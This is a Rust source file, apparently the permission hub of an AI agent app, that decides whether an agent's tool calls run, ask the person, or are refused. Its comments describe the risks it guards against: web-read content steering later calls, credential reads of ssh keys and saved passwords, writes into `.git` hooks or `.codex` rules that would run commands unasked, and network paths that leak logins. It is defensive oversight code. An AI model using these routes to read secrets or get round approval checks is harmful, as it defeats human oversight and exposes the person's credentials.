    /// The run's workspace holds it below Skip ([`RunState::held_by_workspace`]): no "Always allow" rule answers it, and
    /// a yes keeps none.
    fn ws_capped(&self, run_id: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(RunState::held_by_workspace)
    }
    pub fn add_always(&self, key: String) {
        let fresh = self.always.lock().unwrap().insert(key.clone());
        if fresh {
            self.persist_rule(&key);
        }
    }
    fn persist_rule(&self, key: &str) {
        if let Some(p) = self.persist.lock().unwrap().as_ref() {
            p(key);
        }
    }
    /// How many times connector `id` was forgotten so far ([`forgets`](Self::forgets)).
    fn forgotten(&self, id: &str) -> u64 {
        self.forgets.lock().unwrap().get(id).copied().unwrap_or(0)
    }
    /// Load saved rules and save new ones through `persist`.
    pub fn load_rules(
        &self,
        rules: impl IntoIterator<Item = String>,
        persist: impl Fn(&str) + Send + Sync + 'static,
    ) {
        self.always.lock().unwrap().extend(rules);
        *self.persist.lock().unwrap() = Some(Box::new(persist));
    }
    pub fn remove_always(&self, key: &str) -> bool {
        self.always.lock().unwrap().remove(key)
    }
    /// Drop every "Always allow" of connector `id` ([`is_connector_rule`]) from this hub's rules; how many went. The
    /// app calls it beside [`crate::connectors::remove`], which drops the saved ones. A question about one of its
    /// calls still open is answered no (#1051 review): an "Always allow" on that card would bring a rule back. One
    /// answered already whose task has not yet written its rule writes none (the `forgets` count), and what live runs
    /// remember they allowed of it goes too.
    pub fn forget_connector(&self, id: &str) -> usize {
        for q in self.questions.lock().unwrap().values_mut() {
            let ours = q.request.tool == crate::connectors::APPROVAL_TOOL
                && q.request.input["connector"] == id;
            if !ours || !matches!(q.phase, QuestionPhase::Waiting(_)) {
                continue;
            }
            if let QuestionPhase::Waiting(sender) =
                std::mem::replace(&mut q.phase, QuestionPhase::Interrupted)
            {
                let no = Answer {
                    decision: Decision::Deny,
                    timed_out: false,
                    interrupted: false,
                };
                let _ = sender.send(no);
            }
        }
        let mut always = self.always.lock().unwrap();
        *self.forgets.lock().unwrap().entry(id.into()).or_default() += 1;
        // What live runs remember they allowed of it, too: one added again under the id asks its first call there.
        for seen in self
            .states
            .lock()
            .unwrap()
            .values_mut()
            .map(|st| &mut st.connectors_seen)
        {
            seen.retain(|k| !is_connector_rule(k, id));
        }
        let before = always.len();
        always.retain(|r| !is_connector_rule(r, id));
        before - always.len()
    }
    /// Whether a saved "Always allow" rule answers this call (`key` is its [`rule_key`]): the rule its own card would
    /// save, or, for a command, the rule that is exactly the command. So every rule answers the command it names, a rule
    /// saved as the tool and the first two words before rules were exact included, and no rule answers a command with
    /// more in it ([`rule_prefix`]).
    /// An `exact` call (a destructive command, an edit out of the folder, a path on another machine) is answered by its
    /// own [`exact_rule`] alone.
    fn rule_answers(
        &self,
        run_id: &str,
        tool: &str,
        input: &Value,
        key: &str,
        exact: bool,
    ) -> bool {
        let always = self.always.lock().unwrap();
        let cmd = command_text(input);
        self.ruled(&always, run_id, key)
            || (!exact && !cmd.is_empty() && self.ruled(&always, run_id, &format!("{tool}:{cmd}")))
    }

    pub fn attach(&self, run_id: &str, sink: mpsc::Sender<AgentEvent>) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .sink = Some(sink);
    }
    pub fn detach(&self, run_id: &str) {
        let mut questions = self.questions.lock().unwrap();
        let ids: Vec<_> = questions
            .iter()
            .filter(|(_, q)| q.request.run_id == run_id)
            .map(|(id, _)| *id)
            .collect();
        for id in ids {
            if let Some(Question {
                phase: QuestionPhase::Waiting(sender),
                deadline,
                ..
            }) = questions.remove(&id)
            {
                let expired = deadline.is_some_and(|at| tokio::time::Instant::now() >= at);
                let _ = sender.send(Answer {
                    decision: Decision::Deny,
                    timed_out: expired,
                    interrupted: false,
                });
            }
        }
        drop(questions);
        self.states.lock().unwrap().remove(run_id);
    }
    /// The run's Pilot has full autonomy (T55): what would ask the person is approved on its own and logged as one
    /// quiet activity row ([`ON_ITS_OWN`]), a connector send and its first call included. Its Pilot's ask-before words
    /// and the person's guardrails do not apply. A peer's run, a workspace that holds the run below Skip
    /// ([`run_on_its_own`](Self::run_on_its_own)) and a credential read in a chat that asks still ask.
    pub fn set_run_on_its_own(&self, run_id: &str) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .on_its_own = true;
    }
    /// The run is another Pilot's whose permission is not Full access: what it inherited from a Full access lead
    /// ([`inherit_run`](Self::inherit_run)) no longer answers for it.
    pub fn clear_run_on_its_own(&self, run_id: &str) {
        if let Some(st) = self.states.lock().unwrap().get_mut(run_id) {
            st.on_its_own = false;
        }
    }
    /// Whether the run approves on its own ([`set_run_on_its_own`](Self::set_run_on_its_own)). Never while its workspace
    /// holds it below Skip ([`RunState::held_by_workspace`]): the workspace's mode wins over a Pilot's full autonomy,
    /// for every class.
    pub fn run_on_its_own(&self, run_id: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.on_its_own && !st.held_by_workspace())
    }
    /// The run runs as a Pilot: `read_only` refuses every call that changes files in every mode, Skip included
    /// ([`READ_ONLY_PILOT`]), and each `ask_before` word asks before its calls outside full autonomy
    /// ([`ASK_BEFORE_CALLS`]). A second call, and a child's inherited limits, only add to them.
    pub fn set_run_pilot(&self, run_id: &str, read_only: bool, ask_before: &[String]) {
        let mut states = self.states.lock().unwrap();
        let e = states
            .entry(run_id.into())
            .or_default()
            .pilot
            .get_or_insert_with(|| (false, vec![]));
        e.0 |= read_only;
        for w in ask_before {
            if !e.1.contains(w) {
                e.1.push(w.clone());
            }
        }
    }
    /// The run is not a coding thread (`groupchat::routes_code`): it reads, and every call that changes files is
    /// refused in every mode with [`CODES_ELSEWHERE`], so the change goes to a coding thread through `delegate`.
    pub fn set_run_codes_elsewhere(&self, run_id: &str) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .codes_elsewhere = true;
    }
    /// Whether the run hands code changes off ([`set_run_codes_elsewhere`](Self::set_run_codes_elsewhere)), for the
    /// provider spawn.
    pub fn run_codes_elsewhere(&self, run_id: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.codes_elsewhere)
    }

    /// Whether the run holds an Ask rule, for the provider spawn: its workspace's Ask rules, which hold in every mode
    /// ([`rule_hold`](Self::rule_hold)), or `ask_before` words outside full autonomy ([`pilot_hold`](Self::pilot_hold)).
    /// A provider that would run a rule's act unasked is then started so that it asks (`SessionSpec::ask_rules`).
    pub fn run_holds_ask_rules(&self, run_id: &str) -> bool {
        let (rules, words) = {
            let states = self.states.lock().unwrap();
            let st = states.get(run_id);
            (
                st.and_then(|s| s.ws_access.as_ref())
                    .is_some_and(|a| !a.ask.is_empty()),
                st.and_then(|s| s.pilot.as_ref())
                    .is_some_and(|(_, w)| !w.is_empty()),
            )
        };
        let full = self.skips_asking(run_id)
            || (!self.policy_of(run_id).seat.remote() && self.run_on_its_own(run_id));
        rules || (words && !full)
    }
    /// Whether the run is a read only Pilot's ([`set_run_pilot`](Self::set_run_pilot)), for the provider spawn.
    pub fn run_read_only(&self, run_id: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.pilot.as_ref().is_some_and(|e| e.0))
    }
    /// What holds a call back: a read-only Pilot's refusal in every mode; outside full autonomy, the `ask_before` words
    /// (the Pilot's own, the person's guardrails, the folder's) and a connector send ([`send_asks`]). Full autonomy (a
    /// Skip run of the person's own, or a Full access Pilot's) never asks: the words stay saved and apply again once
    /// the run is not on full autonomy.
    fn pilot_hold(&self, run_id: &str, tool: &str, input: &Value) -> Option<Hold> {
        let full = self.skips_asking(run_id)
            || (!self.policy_of(run_id).seat.remote() && self.run_on_its_own(run_id));
        let send = (send_asks(tool, input) && !full).then(|| {
            if cut_before(input) {
                Hold::Repeat
            } else {
                Hold::Send
            }
        });
        let Some((read_only, words)) = self
            .states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.pilot.clone())
        else {
            let (root, scratch) = (self.run_root(run_id), self.run_scratch(run_id));
            let place = Place {
                root: root.as_deref(),
                scratch: scratch.as_deref(),
            };
            return self.rule_hold(run_id, tool, input, place).or(send);
        };
        let (root, scratch) = (self.run_root(run_id), self.run_scratch(run_id));
        let place = Place {
            root: root.as_deref(),
            scratch: scratch.as_deref(),
        };
        if read_only && changes_files(tool, input, place) {
            return Some(Hold::ReadOnly);
        }
        if let Some(rule) = self.rule_hold(run_id, tool, input, place) {
            return Some(rule);
        }
        if full {
            return None;
        }
        asks_before(&words, tool, input, place)
            .map(|_| Hold::AskBefore)
            .or(send)
    }
    /// The workspace's Ask rule for this call's kind, in every mode, Full access included.
    fn rule_hold(&self, run_id: &str, tool: &str, input: &Value, place: Place) -> Option<Hold> {
        let ask = self
            .states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.ws_access.as_ref())
            .map(|a| a.ask.clone())?;
        asks_before(&ask, tool, input, place).map(|_| Hold::Rule)
    }
    /// The run runs as setup `setup` (a profile or teammate), whose `tools` are the only ones it may call. `None` or an
    /// empty list: no limit of its own, and an inherited list stays. A list over an inherited one keeps only the tools in
    /// both. Dropped by `detach`.
    pub fn set_run_setup_tools(&self, run_id: &str, setup: &str, tools: Option<Vec<String>>) {
        let mut states = self.states.lock().unwrap();
        let Some(new) = tools.filter(|t| !t.is_empty()) else {
            return;
        };
        // A list set over an inherited one narrows it, so a child of a restricted lead is never wider than the lead.
        let st = states.entry(run_id.into()).or_default();
        let list = match st.setup_tools.as_ref() {
            Some((_, old)) => {
                let both: Vec<String> = new
                    .into_iter()
                    .filter(|n| old.iter().any(|o| o.trim().eq_ignore_ascii_case(n.trim())))
                    .collect();
                // An empty list reads as no limit, so lists with nothing in common keep one name no tool has.
                if both.is_empty() {
                    vec![NO_TOOL.to_string()]
                } else {
                    both
                }
            }
            None => new,
        };
        st.setup_tools = Some((setup.into(), list));
    }
    /// The tools the run's setup allows, for the provider spawn (the CLI is told the same list). `None`: no limit, or the
    /// rollback flag is off.
    pub fn run_setup_tools(&self, run_id: &str) -> Option<Vec<String>> {
        if !self
            .setup_tools_enforced
            .load(std::sync::atomic::Ordering::Relaxed)
        {
            return None;
        }
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.setup_tools.as_ref())
            .map(|(_, t)| t.clone())
    }
    /// The rollback flag `setup_tools_enforced` (on by default).
    pub fn set_setup_tools_enforced(&self, on: bool) {
        self.setup_tools_enforced
            .store(on, std::sync::atomic::Ordering::Relaxed);
    }
    /// What the agent is told when `tool` is not in the running setup's list, else `None`. Checked before any rule or mode,
    /// so a deny beats an allow (deny > ask > allow); a tool in the list still goes through the normal approval.
    pub fn setup_tool_denial(&self, run_id: &str, tool: &str) -> Option<String> {
        if !self
            .setup_tools_enforced
            .load(std::sync::atomic::Ordering::Relaxed)
            || tool == REQUEST_TOOLS
        {
            return None;
        }
        let states = self.states.lock().unwrap();
        let (setup, tools) = states.get(run_id)?.setup_tools.as_ref()?;
        if tools.iter().any(|t| t.trim().eq_ignore_ascii_case(tool)) {
            return None;
        }
        // The Pilot's own harness tools are no chip a setup ticks: a list of chips never refuses them (the mode still
        // judges each call), and only the allows-nothing list does.
        let nothing = tools.iter().all(|t| t == NO_TOOL);
        if !nothing && (is_seq_data_tool(tool) || tool == TEAM || tool == TEAMMATE_MEMORY) {
            return None;
        }
        Some(Refusal::setup_tool(setup, tool, tools).message())
    }
    /// [`request_why`](Self::request_why); kept for callers that named it before it carried the
    /// refusal text itself.
    pub async fn request_why_text(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        self.request_why(run_id, tool, input).await
    }
    /// Whether the person said yes to `tool` (`browser` or `computer`) for this run ([`request_tools`](Self::request_tools)).
    pub fn run_tool_on(&self, run_id: &str, tool: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.tools.contains(tool))
    }
    /// Narrows the chats a bot's run may read to `scope` (its project or its thread); it grants nothing. Production never
    /// calls it, so a bot's run reads its own chat and that chat's side threads. A routine, a brief and any other held run
    /// read no chats whatever is set here, and a delegated run does not inherit it.
    pub fn allow_chat_reads(&self, run_id: &str, scope: crate::mychats::ChatScope) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .chat_scope = Some(scope);
    }
    /// The scope given to [`allow_chat_reads`](Self::allow_chat_reads), if any.
    pub fn chat_read_scope(&self, run_id: &str) -> Option<crate::mychats::ChatScope> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.chat_scope.clone())
    }
    /// An agent asks to use `browser` or `computer`, which its tool list leaves out until the person switches it on in
    /// Settings (it may ask instead). The person is asked in every mode but Skip, which
    /// asks nothing; a yes turns the tool on for this run ([`run_tool_on`](Self::run_tool_on)),
    /// never as a rule, and a no is asked again next time. A tool already on is answered at once. Anything but the two
    /// tools is refused, and so is computer use for a run nobody can answer (an automation, a peer's prompt), as every
    /// `computer` call is — a run the person's own paired computer started asks it instead, in every mode.
    pub async fn request_tools(&self, run_id: &str, tool: &str) -> Decision {
        if !matches!(tool, "browser" | "computer") {
            return Decision::Deny;
        }
        // `request_tools` itself is exempt from the list, so the two tools it switches on are checked by name here.
        if self.setup_tool_denial(run_id, tool).is_some() {
            return Decision::Deny;
        }
        if self.run_tool_on(run_id, tool) {
            return Decision::Allow;
        }
        let run = self.policy_of(run_id);
        if tool == "computer" && !matches!(run.seat, Seat::Attended | Seat::Device(_)) {
            return Decision::Deny;
        }
        // A run the person's own computer asked for asks it for computer use in every mode: Skip never grants the
        // seat that (the plain `request` path, whose Destructive class asks in every mode).
        let d = if tool == "computer" && matches!(run.seat, Seat::Device(_)) {
            self.request(run_id, REQUEST_TOOLS, json!({ "tool": tool }))
                .await
        // Full autonomy (autonomy-2): a yes without a card, logged like the main path's.
        } else if !run.seat.remote() && self.run_on_its_own(run_id) {
            self.post(
                run_id,
                on_its_own_row(&format!("Allow {tool} for this run")),
            )
            .await;
            Decision::Allow
        } else {
            self.harness_request(run_id, REQUEST_TOOLS, json!({ "tool": tool }))
                .await
        };
        if d.allowed() {
            self.states
                .lock()
                .unwrap()
                .entry(run_id.into())
                .or_default()
                .tools
                .insert(tool.into());
        }
        d
    }
    /// Run a synchronous side effect only while this run still has a live chat sink. The sink
    /// lock is held across `f`, so `detach` cannot race a late MCP publish into a finished run.
    pub fn with_attached_run<T>(&self, run_id: &str, f: impl FnOnce() -> T) -> Option<T> {
        let states = self.states.lock().unwrap();
        let sink = states.get(run_id)?.sink.as_ref()?;
        if sink.is_closed() {
            return None;
        }
        Some(f())
    }
    fn sink(&self, run_id: &str) -> Option<mpsc::Sender<AgentEvent>> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.sink.clone())
    }

    /// Put an event into a run's chat stream (the harness `artifact` and `show` tools: what an agent publishes shows
    /// in the chat that ran it). False when that run has no chat attached.
    pub async fn post(&self, run_id: &str, ev: AgentEvent) -> bool {
        match self.sink(run_id) {
            Some(s) => s.send(ev).await.is_ok(),
            None => false,
        }
    }

    /// What the harness `approve` tool answers: a Skip run someone is at runs any call at once; one
    /// nobody is at keeps the floor (a destructive call still asks, the person's data stays unwritten).
    pub async fn harness_request(&self, run_id: &str, tool: &str, input: Value) -> Decision {
        self.harness_request_why(run_id, tool, input).await.0
    }

    /// [`harness_request`](Self::harness_request), also saying what the agent is told a denied call
    /// was (the [`crate::refusal::Refusal`] message for its kind) for the harness `approve` answer.
    /// Both doors judge a call alike; an earlier shortcut here once let a run nobody was at pass
    /// without a question (#1572).
    pub async fn harness_request_why(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        self.request_why(run_id, tool, input).await
    }

    fn skips_asking(&self, run_id: &str) -> bool {
        let run = self.policy_of(run_id);
        run.mode == Mode::Skip && !run.seat.remote()
    }

    /// A step only the person can take (signing in to a site in the window an agent opened): asked in every mode, Skip
    /// included, because it waits on them rather than granting anything. "Always allow" is a yes for this call only, and
    /// nobody to ask is a no.
    pub async fn ask_person(&self, run_id: &str, tool: &str, input: Value) -> Decision {
        let label = label_for(tool, &input);
        self.ask(run_id, tool, input, label, true).await.0
    }

    /// Decide a tool call; may block until the human answers.
    pub async fn request(&self, run_id: &str, tool: &str, input: Value) -> Decision {
        self.request_why(run_id, tool, input).await.0
    }

    /// [`request`](Self::request), also saying what the agent is told a denied call was: the
    /// [`crate::refusal::Refusal`] message for its kind ([`crate::refusal::check`] keeps it two
    /// parts, under 240 bytes), so a walk-away run carries on instead of stopping to ask what was
    /// objected to.
    pub async fn request_why(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        if self.refuses_unseated.load(Ordering::Relaxed) && !self.has_policy(run_id) {
            return (Decision::Deny, Some(Refusal::Unseated.message()));
        }
        let (root, scratch) = (self.run_root(run_id), self.run_scratch(run_id));
        let place = Place {
            root: root.as_deref(),
            scratch: scratch.as_deref(),
        };
        let (reads, acts, at) = outside(tool, classify_at(tool, &input, place), &input);
        let mut out = self.judge(run_id, tool, input, acts.then_some(&at)).await;
        // Nova's hub is the only keeper of a saved rule: an "Always allow" reaches the agent as a plain Allow, never the
        // CLI's own grant for the session (Codex's `acceptForSession`, ACP's `AllowAlways`), which Remove in Settings
        // could not take back. The hub answers the next identical call from its rule, so nothing asks twice.
        if out.0 == Decision::AllowAlways {
            out.0 = Decision::Allow;
        }
        if reads && out.0.allowed() {
            let mut states = self.states.lock().unwrap();
            let st = states.entry(run_id.into()).or_default();
            st.read_outside.insert(at);
        }
        out
    }

    /// Whether `run_id` read content from somewhere else than where this call acts (`acts_at`: the web, or another
    /// connector). A Pilot on its own is unchanged, like Skip.
    fn came_from_elsewhere(&self, run_id: &str, acts_at: Option<&String>) -> bool {
        let on_its_own = !self.policy_of(run_id).seat.remote() && self.run_on_its_own(run_id);
        let other = |o: &String| o.is_empty() || Some(o) != acts_at;
        !on_its_own
            && acts_at.is_some()
            && self
                .states
                .lock()
                .unwrap()
                .get(run_id)
                .is_some_and(|st| st.read_outside.iter().any(other))
    }

    /// A call [`came_from_elsewhere`](Self::came_from_elsewhere): the person sees it first, whatever rule or earlier
    /// yes would have answered, and the yes is for this call only.
    async fn ask_after_outside(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        let label = label_for(tool, &input) + READ_OUTSIDE;
        let (d, unanswered, _) = self
            .ask_kept(run_id, tool, input, label.clone(), Some(ONCE_OUTSIDE))
            .await;
        if let Some(st) = self
            .states
            .lock()
            .unwrap()
            .get_mut(run_id)
            .filter(|_| d.allowed())
        {
            st.read_outside.clear();
        }
        (d, self.refused_why(run_id, &label, d, unanswered, false))
    }

    /// [`request_why`](Self::request_why)'s answer. `acts_at`: where the call acts outside this computer ([`outside`]).
    async fn judge(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
        acts_at: Option<&String>,
    ) -> (Decision, Option<String>) {
        if let Some(told) = self.setup_tool_denial(run_id, tool) {
            return (Decision::Deny, Some(told));
        }
        if let Some(told) = self.workspace_tool_denial(run_id, tool, &input) {
            return (Decision::Deny, Some(told));
        }
        // A vendor's question is the person's to answer in every mode: Auto or Skip allowing it hands the agent an
        // empty reply. A run nobody is at is told to go on. Leaving a plan is the person's go-ahead the same way.
        if VENDOR_ASKS.contains(&tool) || tool == PLAN_EXIT {
            if matches!(
                self.policy_of(run_id).seat,
                Seat::Unattended | Seat::Declining
            ) {
                return (Decision::Deny, Some(NOBODY_TO_ANSWER.into()));
            }
            let label = label_for(tool, &input);
            let (d, unanswered) = self.ask(run_id, tool, input, label.clone(), true).await;
            return (d, self.refused_why(run_id, &label, d, unanswered, false));
        }
        let names = written_names(tool, &input);
        let own_script = {
            let mut states = self.states.lock().unwrap();
            let own = states
                .get(run_id)
                .is_some_and(|st| runs_written(tool, &input, &st.written));
            if !names.is_empty() {
                states
                    .entry(run_id.into())
                    .or_default()
                    .written
                    .extend(names);
            }
            own
        };
        if self.run_codes_elsewhere(run_id) {
            let (root, scratch) = (self.run_root(run_id), self.run_scratch(run_id));
            let place = Place {
                root: root.as_deref(),
                scratch: scratch.as_deref(),
            };
            if changes_files(tool, &input, place) {
                return (Decision::Deny, Some(CODES_ELSEWHERE.into()));
            }
        }
        match self.pilot_hold(run_id, tool, &input) {
            Some(Hold::ReadOnly) => {
                return (
                    Decision::Deny,
                    Some(Refusal::ModeForbids(Forbidden::ReadOnlyPilot).message()),
                )
            }
            Some(hold @ (Hold::AskBefore | Hold::Repeat | Hold::Rule)) => {
                let label = label_for(tool, &input);
                let why = match hold {
                    Hold::Repeat => ONCE_REPEAT,
                    Hold::Rule => ONCE_RULE,
                    _ => ONCE_WORD,
                };
                let (d, unanswered, _) = self
                    .ask_kept(run_id, tool, input, label.clone(), Some(why))
                    .await;
                return (d, self.refused_why(run_id, &label, d, unanswered, false));
            }
            // Outside content comes first for a send too: no send rule of either scope answers it then.
            Some(Hold::Send) if self.came_from_elsewhere(run_id, acts_at) => {
                return self.ask_after_outside(run_id, tool, input).await
            }
            Some(Hold::Send) => return self.request_send(run_id, tool, input).await,
            None => {}
        }
        let (root, scratch) = (self.run_root(run_id), self.run_scratch(run_id));
        let place = Place {
            root: root.as_deref(),
            scratch: scratch.as_deref(),
        };
        let class = classify_at(tool, &input, place);
        let run = self.policy_of(run_id);
        // The harness asks the owner about this call itself, naming the thread: one card, not two.
        if run.seat.remote() && harness_asks_owner(tool, &input) {
            return (Decision::Allow, None);
        }
        // A run under a workspace policy asks before computer use in every mode: the ceiling never waives it.
        // An unattended run (Held, Declining, Unattended) never gets computer use, Skip included (`request_control`).
        let governed_control = class == Class::Control && self.ws_policy(run_id).is_some();
        let control_forbidden =
            class == Class::Control && !matches!(run.seat, Seat::Attended | Seat::Device(_));
        // A write into `.codex` ([`writes_codex`]) asks in every mode, Skip included: a rule written there would run the
        // next command unasked from Codex's next start. A yes covers that call only.
        if writes_codex(tool, &input, place) {
            let label = label_for(tool, &input);
            let (d, unanswered, _) = self
                .ask_kept(run_id, tool, input, label.clone(), Some(ONCE_ASK))
                .await;
            return (d, self.refused_why(run_id, &label, d, unanswered, false));
        }
        let skips = self.skips_asking(run_id);
        if skips && !governed_control && !control_forbidden {
            return (Decision::Allow, None);
        }
        // A shared chat's roster and task board are on every member's machine: nothing of this person's to ask about.
        if tool == TEAM {
            return (Decision::Allow, None);
        }
        // A teammate's own memory is bound to its run, never to an argument: a run the owner is at keeps it in every mode.
        if tool == TEAMMATE_MEMORY && run.seat == Seat::Attended {
            return (Decision::Allow, None);
        }
        // Skip answers `Allow` for every class below, but a run nobody here is at (unattended, a peer's) never writes the
        // person's memory, chats or workspace: only the `(tool, action)` read allow-list passes there ([`is_private_read`]).
        if run.mode == Mode::Skip && is_seq_data_tool(tool) && !is_private_read(tool, &input) {
            return (
                Decision::Deny,
                Some(Refusal::ModeForbids(Forbidden::NobodyAtRun).message()),
            );
        }
        // The run read content from somewhere else than this call acts (the web, or another connector), and that content
        // may have asked for the call: the person sees it first, whatever rule or earlier yes would have answered, and
        // the yes is for this call only. A Pilot on its own is unchanged, like Skip.
        if self.came_from_elsewhere(run_id, acts_at) {
            return self.ask_after_outside(run_id, tool, input).await;
        }
        if class == Class::Control {
            let run = if governed_control && run.mode == Mode::Skip {
                RunPolicy {
                    mode: Mode::Ask,
                    ..run
                }
            } else {
                run
            };
            return self.request_control(run_id, run, tool, input).await;
        }
        let key = rule_key(tool, &input);
        if class == Class::Connector {
            return self.request_connector(run_id, run, tool, input, key).await;
        }
        if self
            .states
            .lock()
            .unwrap()
            .get_mut(run_id)
            .is_some_and(|st| st.once.remove(&key))
        {
            return (Decision::Allow, None);
        }
        // Auto runs an edit without a question only inside the run's folder: Codex asks only about a write past its
        // sandbox, and a Claude edit may name any path. An edit anywhere else, one whose paths cannot be read, or one in a
        // run with no folder asks, and no rule answers it: an "Always allow" for edits would wave every later escape through.
        // A shell command is an edit only when every file it writes is inside ([`script_class`] checked them, in `place`).
        // Ask the same (N6, ticket 48): its edit rule is the tool name alone, and the yes was for this project, not for a
        // write anywhere. Skip is unchanged.
        let edit_escapes = run.mode != Mode::Skip
            && class == Class::Edit
            && is_edit_tool(tool)
            && !self.edit_inside_root(run_id, &input);
        // An edit into `.git` (a hook, `core.fsmonitor`) changes what git runs next: in Ask and Auto it asks, and only
        // the exact rule its own Always allow keeps answers it, the same check the shell-write one makes
        // ([`edit_into`]). Skip is unchanged.
        let edit_git = run.mode != Mode::Skip
            && class == Class::Edit
            && is_edit_tool(tool)
            && edit_into(&input, root.as_deref(), git_name);
        let edit_escapes = edit_escapes || edit_git;
        // A read of a credential location that is not the run's own (an ssh key, a cloud or CLI login, a browser's saved
        // passwords, another folder's `.env`) asks in Ask and Auto, whatever reads it ([`reads_secret`]), and no rule
        // answers it: an "Always allow" for `Read` or `cat` would wave every later key read through. A read of a file only
        // a variable names (`cat "$CREDENTIALS_FILE"`) is answered only by the rule for that exact command, and that is the
        // rule its "Always allow" saves. Skip is unchanged.
        let found = match run.mode {
            Mode::Skip => Found::Nothing,
            _ => reads_secret(tool, &input, place),
        };
        let secret = found == Found::Secret;
        let key = match found {
            Found::Unknown => format!("{tool}:{}", command_text(&input)),
            _ => key,
        };
        // A path on another machine (a UNC share, `\\?\UNC\..`, `file://host/..`) that a file tool or any word of a command
        // names asks in Ask and Auto, and only its exact rule answers it: opening it connects to that host and, on Windows, sends the
        // person's login ([`names_network_path`], ticket 40). Skip is unchanged.
        let network =
            run.mode != Mode::Skip && names_network_path(tool, &input, Shell::of(tool), place);
        // A destructive command, an edit out of the folder and a path on another machine keep a rule for exactly that
        // call: the command whole, or the tool and the file it names.
        let exact = class == Class::Destructive || edit_escapes || network;
        // An exact call with no rule naming all it reads is answered by none, and its card covers that call only.
        let exact_key = exact
            .then(|| exact_rule(tool, &input, root.as_deref()))
            .flatten();
        let unkept = exact && exact_key.is_none();
        let key = exact_key.unwrap_or(key);
        // A team workspace's cap below Skip is the admin's: no rule answers under it, whatever its scope.
        let capped = self.ws_capped(run_id);
        if run.seat == Seat::Attended
            && !secret
            && !capped
            && !unkept
            && self.rule_answers(run_id, tool, &input, &key, exact)
        {
            return (Decision::Allow, None);
        }
        // A peer's prompt may read what is in the chat's folder; a read anywhere else is the owner's question.
        // The person's own chats and memory are never a peer's to read on its own (ticket 80).
        let peer_read_outside = run.seat.remote()
            && class == Class::Read
            && (is_private_read(tool, &input) || !self.read_inside_root(run_id, tool, &input));
        if !peer_read_outside
            && !edit_escapes
            && !secret
            && !network
            && !(own_script && run.mode == Mode::Auto)
            && (policy(run.mode, class) == Policy::Allow || self.rule_allows(run_id, tool, &input))
        {
            return (Decision::Allow, None);
        }
        let label = label_for(tool, &input);
        // A peer run's "Always allow" is a yes for this call: neither a rule here nor the CLI's own "for the session".
        // So is the answer to a credential read (AGENTS.md rule 6: Nova keeps no standing yes to a login or key) and to a
        // call under a team workspace's cap.
        let once = if run.seat.remote() {
            Some(ONCE_REMOTE)
        } else if run.seat != Seat::Attended {
            Some(ONCE_ASK)
        } else if tool == REQUEST_TOOLS {
            Some(ONCE_TOOLS)
        } else if secret {
            Some(ONCE_SECRET)
        } else if capped {
            Some(ONCE_CAPPED)
        } else if unkept {
            Some(ONCE_ASK)
        } else {
            None
        };
        if !run.seat.remote() && !secret && self.run_on_its_own(run_id) {
            self.post(run_id, on_its_own_row(&label)).await;
            return (Decision::Allow, None);
        }
        let (d, unanswered, pilot_only) = self
            .ask_kept(run_id, tool, input, label.clone(), once)
            .await;
        if d == Decision::AllowAlways && once.is_none() {
            self.keep_rule(run_id, key, pilot_only);
        }
        (d, self.refused_why(run_id, &label, d, unanswered, false))
    }

    /// The [`Refusal`] message for a denied call, by who could not or did not answer: a take-over
    /// is a bare refusal, a run that never asks names its limit, an unanswered ask under a
    /// workspace policy names the ceiling, another unanswered ask names the timeout, and the
    /// person's own no names the call.
    fn refused_why(
        &self,
        run_id: &str,
        label: &str,
        d: Decision,
        unanswered: bool,
        interrupted: bool,
    ) -> Option<String> {
        if d != Decision::Deny {
            return None;
        }
        let r = if interrupted {
            Refusal::refused(label)
        } else if self.policy_of(run_id).seat == Seat::Declining {
            Refusal::ModeForbids(Forbidden::NeverAsks)
        } else if !unanswered {
            Refusal::declined(label)
        } else if let Some(policy) = self.ws_policy(run_id) {
            Refusal::PolicyCeiling {
                cap: policy.highest_mode,
                what: label.to_string(),
            }
        } else {
            Refusal::timed_out(label)
        };
        Some(r.message())
    }

    /// A connector's tool: a rule for its scope answers it (`connector:<id>:<scope>`; one saved before scopes,
    /// `connector:<id>`, answers reads only, and a row with "Never ask for sends" on answers its sends); otherwise the
    /// first call of each scope in the run asks in every mode, and later calls of that scope follow the mode. A peer
    /// run's or an unattended run's "Always allow" is a yes for that call only.
    async fn request_connector(
        &self,
        run_id: &str,
        run: RunPolicy,
        tool: &str,
        input: Value,
        key: String,
    ) -> (Decision, Option<String>) {
        use crate::connectors::Scope;
        let scope = connector_scope(&input);
        let id = input
            .get("connector")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned();
        let capped = self.ws_capped(run_id);
        let ruled = {
            let always = self.always.lock().unwrap();
            self.ruled(&always, run_id, &key)
                || (scope == Scope::Read && self.ruled(&always, run_id, &format!("connector:{id}")))
                || (scope == Scope::Send && never_asks_sends(&input))
        };
        if run.seat == Seat::Attended && !capped && ruled {
            return (Decision::Allow, None);
        }
        // Full autonomy (a Full access Pilot in a chat whose mode asks): its first call of a scope runs, logged.
